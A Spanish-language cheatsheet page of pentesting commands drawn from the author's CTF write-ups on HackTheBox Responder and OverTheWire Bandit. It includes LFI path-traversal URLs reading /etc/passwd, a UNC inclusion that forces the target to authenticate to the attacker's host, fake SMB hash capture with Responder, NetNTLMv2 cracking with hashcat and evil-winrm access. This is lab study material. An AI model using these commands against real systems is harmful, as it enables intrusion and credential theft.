---
description: Los comandos que uso de verdad, agrupados por fase.
icon: code
cover: ../.gitbook/assets/cover-notas.jpg
coverY: 0
layout:
  cover:
    visible: true
    size: full
---

# Cheatsheet

Comandos que usé en mis write-ups. Entre corchetes, la máquina donde lo aprendí.

{% tabs %}
{% tab title="Reconocimiento" %}
```bash
# Todos los puertos TCP, rápido [Responder]
sudo nmap -p- --open -sS --min-rate 5000 -n -Pn <IP> -oN allPorts

# Versiones y scripts sobre los puertos abiertos
nmap -sCV -p<puertos> <IP> -oN targeted

# Servicios en un rango de puertos [Bandit]
nmap -sV -p 31000-32000 localhost

# Agregar el host virtual [Responder]
echo "<IP> host.htb" | sudo tee -a /etc/hosts
```
{% endtab %}

{% tab title="Web" %}
```bash
# Prueba de LFI en Windows [Responder]
http://<host>/?page=../../../../../../../../windows/system32/drivers/etc/hosts

# Prueba de LFI en Linux
http://<host>/?page=../../../../../../etc/passwd

# Inclusión UNC para capturar NetNTLMv2 [Responder]
http://<host>/?page=//<MI_IP>/somefile
```
{% endtab %}

{% tab title="Credenciales" %}
```bash
# Servidor SMB falso para capturar hashes [Responder]
sudo responder -I tun0

# Crackear NetNTLMv2 [Responder]
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```
{% endtab %}

{% tab title="Acceso" %}
```bash
# WinRM con credenciales [Responder]
evil-winrm -i <IP> -u <usuario> -p '<password>'

# SSH con clave privada [Bandit]
chmod 600 id_rsa && ssh -i id_rsa <usuario>@<IP> -p <puerto>

# Servicio TLS [Bandit]
openssl s_client -connect <host>:<puerto> -quiet
```
{% endtab %}

{% tab title="Linux" %}
```bash
# Buscar archivos por dueño, grupo y tamaño [Bandit]
find / -type f -user <u> -group <g> -size 33c 2>/dev/null

# Líneas únicas [Bandit]
sort data.txt | uniq -u

# Decodificar [Bandit]
base64 -d data.txt
tr 'A-Za-z' 'N-ZA-Mn-za-m' < data.txt

# Tareas programadas [Bandit]
ls -la /etc/cron.d/
```
{% endtab %}
{% endtabs %}
